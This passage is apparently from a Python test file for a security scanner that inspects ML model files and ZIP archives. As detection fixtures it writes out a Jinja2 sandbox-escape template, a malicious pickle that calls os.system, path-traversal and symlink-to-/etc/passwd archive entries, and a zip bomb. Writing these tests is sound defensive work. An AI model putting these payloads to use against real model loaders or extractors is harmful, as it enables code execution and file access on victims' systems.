    assert result.success is False
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "manifest_parse_failed" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_mxnet_shaped_tokenizer_config_preserves_direct_jinja_analysis(tmp_path: Path) -> None:
    extracted_member = tmp_path / "tokenizer_config.json"
    extracted_member.write_text(
        '{"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_mxnet_manifest_honors_excluded_jinja_selection(tmp_path: Path) -> None:
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["mxnet", "manifest"], "cache_enabled": False},
    )

    assert result.scanner_name == "mxnet"
    assert "jinja2_template" in result.metadata["skipped_scanner_ids"]
    assert not any(check.name == "Jinja2 Template Injection Detection" for check in result.checks)


def test_scan_nested_file_mxnet_generation_config_runs_selected_jinja_when_manifest_excluded(tmp_path: Path) -> None:
    extracted_member = tmp_path / "generation_config.json"
    extracted_member.write_text(
        '{"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["mxnet", "jinja2_template"], "cache_enabled": False},
    )

    assert result.scanner_name == "mxnet"
    assert "manifest" in result.metadata["skipped_scanner_ids"]
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_mxnet_routed_tokenizer_duplicate_override_preserves_direct_jinja_analysis(
    tmp_path: Path,
) -> None:
    extracted_member = tmp_path / "tokenizer_config.json"
    extracted_member.write_text(
        '{"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load"}],"arg_nodes":[0],"heads":[[0,0,0]],"nodes":[]}',
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["mxnet", "jinja2_template"], "cache_enabled": False},
    )

    assert result.scanner_name == "mxnet"
    assert "mxnet_symbol_invalid_structure" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_xgboost_chat_template_preserves_direct_jinja_analysis(tmp_path: Path) -> None:
    _assert_xgboost_jinja_preserved(tmp_path, ("chat_template.json"))


def test_scan_nested_file_malformed_xgboost_chat_template_preserves_direct_jinja_analysis(tmp_path: Path) -> None:
    extracted_member = tmp_path / "chat_template.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",',
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["xgboost", "jinja2_template"], "cache_enabled": False},
    )

    assert result.scanner_name == "xgboost"
    assert "xgboost_json_parse_failed" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_keeps_oversized_renamed_overlap_on_bounded_mxnet_route(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 512)
    monkeypatch.setattr("modelaudit.scanners.mxnet_scanner.MAX_SYMBOL_READ_BYTES", 512)
    extracted_member = tmp_path / "payload.meta"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],"padding":"' + ("x" * 600) + '"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert result.success is False
    assert "mxnet_symbol_truncated" in result.metadata["scan_outcome_reasons"]
    assert "mxnet_symbol_parse_failed" in result.metadata["scan_outcome_reasons"]
    assert not any(check.name == "JSON Parsing" for check in result.checks)


@pytest.mark.parametrize("version", ["[1,7,4]", '"malformed"'])
def test_scan_nested_file_xgboost_only_oversized_renamed_overlap_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    version: str,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 512)
    extracted_member = tmp_path / "payload.meta"
    extracted_member.write_text(
        '{"version":' + version + ',"learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],"padding":"' + ("x" * 600) + '"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "max_file_read_size_exceeded" in result.metadata["scan_outcome_reasons"]
    assert any(check.name == "File Size Limit" for check in result.checks)


def test_scan_nested_file_symbol_routed_params_preserves_raw_text_findings(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 512)
    monkeypatch.setattr("modelaudit.scanners.mxnet_scanner.MAX_SYMBOL_READ_BYTES", 512)
    extracted_member = tmp_path / "payload-0000.params"
    extracted_member.write_text(
        '{"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        '"version":[1,7,4],"learner":{"malicious_code":"os.system()"},"padding":"' + ("x" * 1024) + '"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any("Suspicious executable token" in issue.message for issue in result.issues)
    assert "mxnet_symbol_truncated" in result.metadata["scan_outcome_reasons"]


@pytest.mark.parametrize("filename", ["payload.dat", "payload.meta"])
def test_scan_nested_file_fails_closed_when_mxnet_structure_is_beyond_bounded_probe(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    filename: str,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        (" " * 129) + '{"nodes":[{"op":"Custom","name":"load"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"
    check = next(check for check in result.checks if check.name == "MXNet Symbol Routing")
    assert "bounded JSON probe reached its limit" in check.message


def test_scan_nested_file_inconclusive_mxnet_route_composes_jax_analysis(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "ambiguous-jax.dat"
    extracted_member.write_text(
        '{"framework":"jax","nodes":[{"attrs":"'
        + ("x" * 129)
        + '","op":"Custom","name":"load"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        '"payload":"jax.experimental.host_callback.call(os.system, \'id\')"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "JSON Pattern Security Check")


def test_scan_nested_file_inconclusive_mxnet_route_composes_escaped_suffix_owned_jax_payload_without_root_marker(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "ambiguous-jax.checkpoint"
    extracted_member.write_text(
        json.dumps(
            {
                "nodes": [{"attrs": "x" * 129, "op": "Custom", "name": "load"}],
                "arg_nodes": [0],
                "heads": [[0, 0, 0]],
                "payload": "jax.experimental.io_callback",
            }
        ).replace("jax.experimental.io_callback", r"j\u0061x.experimental.io_callback"),
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "JSON Pattern Security Check")


def test_scan_nested_file_inconclusive_mxnet_route_does_not_compose_ambiguous_large_foreign_json(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "ambiguous-large-foreign.dat"
    extracted_member.write_text(
        json.dumps(
            {
                "nodes": [{"attrs": "x" * 129, "op": "Custom", "name": "load"}],
                "arg_nodes": [0],
                "heads": [[0, 0, 0]],
                "padding": "x" * (file_detection.JAX_JSON_CHECKPOINT_ROUTING_READ_BYTES + 16),
            }
        ),
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.metadata["scan_outcome_reasons"] == ["mxnet_symbol_routing_incomplete"]
    assert not any(check.name == "JSON Checkpoint Analysis Limit" for check in result.checks)


def test_scan_nested_file_inconclusive_mxnet_route_preserves_jax_incomplete_reason(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    nested_payload: dict[str, Any] = {"value": "safe"}
    for _ in range(2 * JaxCheckpointScanner._MAX_METADATA_TRAVERSAL_DEPTH):
        nested_payload = {"nested": nested_payload}
    extracted_member = tmp_path / "ambiguous-deep-jax.dat"
    extracted_member.write_text(
        json.dumps(
            {
                "framework": "jax",
                "nodes": [{"attrs": "x" * 129, "op": "Custom", "name": "load"}],
                "arg_nodes": [0],
                "heads": [[0, 0, 0]],
                "payload": nested_payload,
            }
        ),
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.metadata["scan_outcome_reasons"] == [
        "jax_metadata_traversal_depth_limit",
        "mxnet_symbol_routing_incomplete",
    ]
    assert any(check.name == "JSON Metadata Traversal Depth Limit" for check in result.checks)


def test_scan_nested_file_fails_closed_when_mxnet_prefix_exceeds_nesting_budget(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "deep-prefix.dat"
    extracted_member.write_text(
        '{"metadata":'
        + ("[" * 65)
        + "0"
        + ("]" * 65)
        + ',"nodes":[{"op":"Custom","name":"load"}],"arg_nodes":[0],"heads":[[0,0,0]],"padding":"'
        + ("x" * 129)
        + '"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"


def test_scan_nested_file_small_renamed_mxnet_value_budget_before_structure_fails_closed(tmp_path: Path) -> None:
    extracted_member = tmp_path / "padded.jpg"
    extracted_member.write_text(
        '{"padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert extracted_member.stat().st_size < file_detection.MXNET_SYMBOL_SIGNATURE_READ_BYTES
    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"


def test_scan_nested_file_inconclusive_params_routing_preserves_raw_findings(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload-0000.params"
    extracted_member.write_text(
        '{"metadata":"\u007fELF os.system()","padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["mxnet"], "cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"
    assert any("Potential executable signature found in params blob" in issue.message for issue in result.issues)
    assert any("Suspicious executable token" in issue.message for issue in result.issues)


def test_scan_nested_file_inconclusive_params_routing_honors_excluded_mxnet(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload-0000.params"
    extracted_member.write_text(
        '{"metadata":"\u007fELF os.system()","padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"
    assert not any("Potential executable signature found in params blob" in issue.message for issue in result.issues)
    assert not any("Suspicious executable token" in issue.message for issue in result.issues)
    assert "mxnet" in result.metadata["skipped_scanner_ids"]
    assert any(
        check.name == "Scanner Selection"
        and check.details.get("skipped_scanner_id") == "mxnet"
        and check.details.get("context") == "inconclusive MXNet params byte analysis"
        and check.details.get("kind") == "embedded"
        for check in result.checks
    )


def test_scan_nested_file_generic_json_value_budget_before_mxnet_structure_detects_library(tmp_path: Path) -> None:
    extracted_member = tmp_path / "model.json"
    extracted_member.write_text(
        '{"padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert extracted_member.stat().st_size < file_detection.MXNET_SYMBOL_SIGNATURE_READ_BYTES
    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)


def test_scan_nested_file_fails_closed_for_post_budget_shadowed_mxnet_nodes(tmp_path: Path) -> None:
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"nodes":[],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"


def test_scan_nested_file_generic_json_hint_before_value_budget_resolves_later_mxnet_structure(tmp_path: Path) -> None:
    extracted_member = tmp_path / "model.json"
    extracted_member.write_text(
        '{"heads":[[0,0,0]],"padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)


def test_scan_nested_file_generic_array_heads_before_value_budget_without_mxnet_structure_uses_existing_owner(
    tmp_path: Path,
) -> None:
    _assert_generic_json_owner(tmp_path, ('{"heads":["classification"],"padding":['))


def test_scan_nested_file_scalar_heads_generic_json_uses_existing_owner(tmp_path: Path) -> None:
    _assert_generic_json_owner(tmp_path, ('{"heads":"main","padding":['))


def test_scan_nested_file_generic_json_with_padded_node_object_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "metadata.json"
    extracted_member.write_text(
        '{"nodes":[{"attrs":"'
        + ("x" * 129)
        + '","op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    _assert_nested_mxnet_routing_incomplete(extracted_member)


@pytest.mark.parametrize("initial_nodes", ["[]", "null"])
def test_scan_nested_file_early_duplicate_mxnet_nodes_without_other_hints_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    initial_nodes: str,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "metadata.json"
    extracted_member.write_text(
        '{"nodes":'
        + initial_nodes
        + ',"padding":"'
        + ("x" * 256)
        + '","nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"


def test_scan_nested_file_oversized_generic_json_with_lone_array_heads_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"heads":["classification"],"padding":"' + ("x" * 256) + '"}',
        encoding="utf-8",
    )

    _assert_nested_mxnet_routing_incomplete(extracted_member)


def test_scan_nested_file_oversized_generic_json_with_mxnet_heads_shape_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"heads":[[0,0,0]],"padding":"'
        + ("x" * 256)
        + '","nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0]}',
        encoding="utf-8",
    )

    _assert_nested_mxnet_routing_incomplete(extracted_member)


def test_scan_nested_file_oversized_generic_json_with_hidden_mxnet_graph_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"padding":"'
        + ("x" * 256)
        + '","nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    _assert_nested_mxnet_routing_incomplete(extracted_member)


def test_zip_scanner_marks_configured_skipped_archive_entries_incomplete(tmp_path: Path) -> None:
    archive_path = tmp_path / "skip-metadata.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("metadata.json", '{"metadata":"' + ("x" * ((10 * 1024 * 1024) + 1)) + '"}')

    result = ZipScanner({"skip_archive_entries": ["metadata.json"], "cache_enabled": False}).scan(str(archive_path))

    assert result.success is False
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.details["entry"] == "metadata.json" for check in _failed_checks(result, "ZIP Member Analysis Coverage")
    )
    assert not any(check.name == "MXNet Symbol Routing" for check in result.checks)


def test_zip_scanner_preserves_executable_name_finding_for_skipped_archive_entry(tmp_path: Path) -> None:
    archive_path = tmp_path / "skipped-executable.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("bin/run.sh", "#!/bin/sh\necho hidden\n")

    result = ZipScanner({"skip_archive_entries": ["bin/run.sh"], "cache_enabled": False}).scan(str(archive_path))

    assert result.success is False
    assert any(
        check.details["entry"] == "bin/run.sh"
        for check in _failed_checks(result, "Executable Archive Member Detection")
    )


def test_zip_scanner_checks_compression_ratio_before_skipping_archive_entry(tmp_path: Path) -> None:
    archive_path = tmp_path / "skipped-bomb.zip"
    with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("model.weights.h5", b"0" * (ZipScanner.MIN_COMPRESSION_BOMB_UNCOMPRESSED_SIZE + 1))

    result = ZipScanner({"skip_archive_entries": ["model.weights.h5"], "cache_enabled": False}).scan(str(archive_path))

    assert any(
        check.details["entry"] == "model.weights.h5" and check.rule_code == "S410"
        for check in _failed_checks(result, "Compression Ratio Check")
    )


def test_zip_scanner_validates_traversal_before_skipping_archive_entry(tmp_path: Path) -> None:
    archive_path = tmp_path / "skipped-traversal.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("../metadata.json", '{"keras_version": "3.0.0"}')

    result = ZipScanner({"skip_archive_entries": ["../metadata.json"], "cache_enabled": False}).scan(str(archive_path))

    assert any(
        check.details["entry"] == "../metadata.json" for check in _failed_checks(result, "Path Traversal Protection")
    )


def test_zip_scanner_validates_readable_symlink_target_before_regular_skip(tmp_path: Path) -> None:
    archive_path = tmp_path / "skipped-symlink.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        info = zipfile.ZipInfo("weights_link")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(info, "../outside.bin")

    result = ZipScanner({"skip_archive_entries": ["weights_link"], "cache_enabled": False}).scan(str(archive_path))

    assert any(
        check.details["entry"] == "weights_link" for check in _failed_checks(result, "Symlink Safety Validation")
    )


def test_zip_scanner_does_not_reopen_known_unreadable_symlink(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    archive_path = tmp_path / "unreadable-symlink.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        info = zipfile.ZipInfo("symlink.txt")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(info, "safe-target.bin")

    with zipfile.ZipFile(archive_path) as archive:
        unreadable_offset = archive.getinfo("symlink.txt").header_offset

    def fail_read(_archive: zipfile.ZipFile, _info: zipfile.ZipInfo) -> str:
        raise AssertionError("known unreadable symlink target should not be reopened")

    monkeypatch.setattr(ZipScanner, "_read_symlink_target", fail_read)

    set_config(ModelAuditConfig(severity={"S406": Severity.CRITICAL}))
    try:
        result = ZipScanner(
            {
                KNOWN_UNREADABLE_ARCHIVE_ENTRY_OFFSETS_CONFIG_KEY: [unreadable_offset],
                "cache_enabled": False,
            }
        ).scan(str(archive_path))
    finally:
        reset_config()

    assert result.success is False
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert not any(check.name == "Symlink Safety Validation" for check in result.checks)
    coverage_checks = _failed_checks(result, "ZIP Member Analysis Coverage")
    assert len(coverage_checks) == 1
    assert coverage_checks[0].details["entry"] == "symlink.txt"
    assert coverage_checks[0].rule_code == "S902"
    assert coverage_checks[0].severity == IssueSeverity.INFO
    assert not any(check.rule_code == "S406" for check in result.checks)


def test_zip_scanner_configured_skip_name_cannot_inherit_symlink_severity_override(tmp_path: Path) -> None:
    archive_path = tmp_path / "configured-skipped-symlink-name.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("symlink.txt", b"ordinary bytes")

    set_config(ModelAuditConfig(severity={"S406": Severity.CRITICAL}))
    try:
        result = ZipScanner({"skip_archive_entries": ["symlink.txt"], "cache_enabled": False}).scan(str(archive_path))
    finally:
        reset_config()

    coverage_checks = [
        check
        for check in _failed_checks(result, "ZIP Member Analysis Coverage")
        if check.details["entry"] == "symlink.txt"
    ]
    assert len(coverage_checks) == 1
    assert coverage_checks[0].rule_code == "S902"
    assert coverage_checks[0].severity == IssueSeverity.INFO
    assert not any(check.rule_code == "S406" for check in result.checks)


def test_zip_scanner_validates_traversal_before_known_unreadable_symlink_skip(tmp_path: Path) -> None:
    archive_path = tmp_path / "unreadable-traversal-symlink.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        info = zipfile.ZipInfo("../weights_link")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(info, "safe-target.bin")

    with zipfile.ZipFile(archive_path) as archive:
        unreadable_offset = archive.getinfo("../weights_link").header_offset

    result = ZipScanner(
        {
            KNOWN_UNREADABLE_ARCHIVE_ENTRY_OFFSETS_CONFIG_KEY: [unreadable_offset],
            "cache_enabled": False,
        }
    ).scan(str(archive_path))

    assert any(
        check.details["entry"] == "../weights_link" for check in _failed_checks(result, "Path Traversal Protection")
    )


def test_scan_zip_fails_closed_when_nested_recognized_header_scanner_is_unavailable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    archive_path = tmp_path / "bundle.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("member.dat", b"header-routed model payload")

    monkeypatch.setattr(archive_dispatch, "detect_file_format", lambda _path: "header_only_model")
    monkeypatch.setattr(archive_dispatch, "detect_file_format_from_magic", lambda _path: "header_only_model")
    monkeypatch.setitem(
        archive_dispatch._HEADER_FORMAT_TO_SCANNER_ID,
        "header_only_model",
        "header_only_scanner",
    )
    monkeypatch.setattr(_registry, "load_scanner_by_id", lambda _scanner_id: None)
    monkeypatch.setattr(_registry, "get_scanner_for_path", lambda _path: None)

    result = ZipScanner({"cache_enabled": False}).scan(str(archive_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    nested_check = next(check for check in result.checks if check.name == "Format Detection")
    assert nested_check.location == f"{archive_path}:member.dat"


def test_scan_zip_preserves_findings_when_nested_keras_scanner_is_unavailable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    nested_keras = io.BytesIO()
    with zipfile.ZipFile(nested_keras, "w") as archive:
        archive.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": []}}))
        archive.writestr("metadata.json", json.dumps({"keras_version": "3.0.0"}))
        archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo pwned"\ntR.')

    archive_path = tmp_path / "bundle.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("nested.keras", nested_keras.getvalue())

    load_scanner = without_keras_zip_scanner(_registry._load_scanner)

    monkeypatch.setattr(_registry, "_load_scanner", load_scanner)

    result = ZipScanner({"cache_enabled": False}).scan(str(archive_path))

    assert result.success is False
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    nested_check = next(check for check in result.checks if check.name == "Format Detection")
    assert nested_check.location == f"{archive_path}:nested.keras"
    assert nested_check.details["preferred_scanner_id"] == "keras_zip"
    assert any(
        issue.rule_code == "S201"
        and issue.location == f"{archive_path}:nested.keras:payload.pkl"
        and issue.details.get("zip_entry") == "nested.keras:payload.pkl"
        for issue in result.issues
    )


class TestZipScanner:
    """Test the ZIP scanner"""

    def setup_method(self):
        """Set up test fixtures"""
        self.scanner = ZipScanner()

    def test_can_handle_zip_files(self):
        """Test that the scanner correctly identifies ZIP files"""
        # Create a temporary zip file
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                z.writestr("test.txt", "Hello World")
            tmp_path = tmp.name

        try:
            assert ZipScanner.can_handle(tmp_path) is True
            assert ZipScanner.can_handle("/path/to/file.txt") is False
            assert ZipScanner.can_handle("/path/to/file.pkl") is False
        finally:
            os.unlink(tmp_path)

    def test_can_handle_does_not_materialize_central_directory(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "routed.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        _forbid_zipfile_open(monkeypatch, "can_handle must not parse the central directory")

        assert ZipScanner.can_handle(str(archive_path)) is True

    def test_can_handle_does_not_claim_stray_local_header_bytes(self, tmp_path: Path) -> None:
        model_path = tmp_path / "weights.bin"
        model_path.write_bytes(b"model metadata PK\x03\x04 embedded tensor bytes")

        assert ZipScanner.can_handle(str(model_path)) is False

    def _assert_escaping_symlink(self, member_name: str, target: str, message_fragment: str) -> None:
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                import stat

                info = zipfile.ZipInfo(member_name)
                info.create_system = 3
                info.external_attr = (stat.S_IFLNK | 0o777) << 16
                z.writestr(info, target)
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            symlink_issues = [i for i in result.issues if "symlink" in i.message.lower()]
            assert any(message_fragment in i.message.lower() for i in symlink_issues)
        finally:
            os.unlink(tmp_path)

    def test_symlink_outside_extraction_root(self):
        """Symlinks resolving outside the extraction root should be flagged."""
        self._assert_escaping_symlink(("link.txt"), ("../evil.txt"), ("outside"))

    def test_symlink_to_critical_path(self):
        """Symlinks targeting critical system paths should be flagged."""
        self._assert_escaping_symlink(("etc_passwd"), ("/etc/passwd"), ("critical system"))

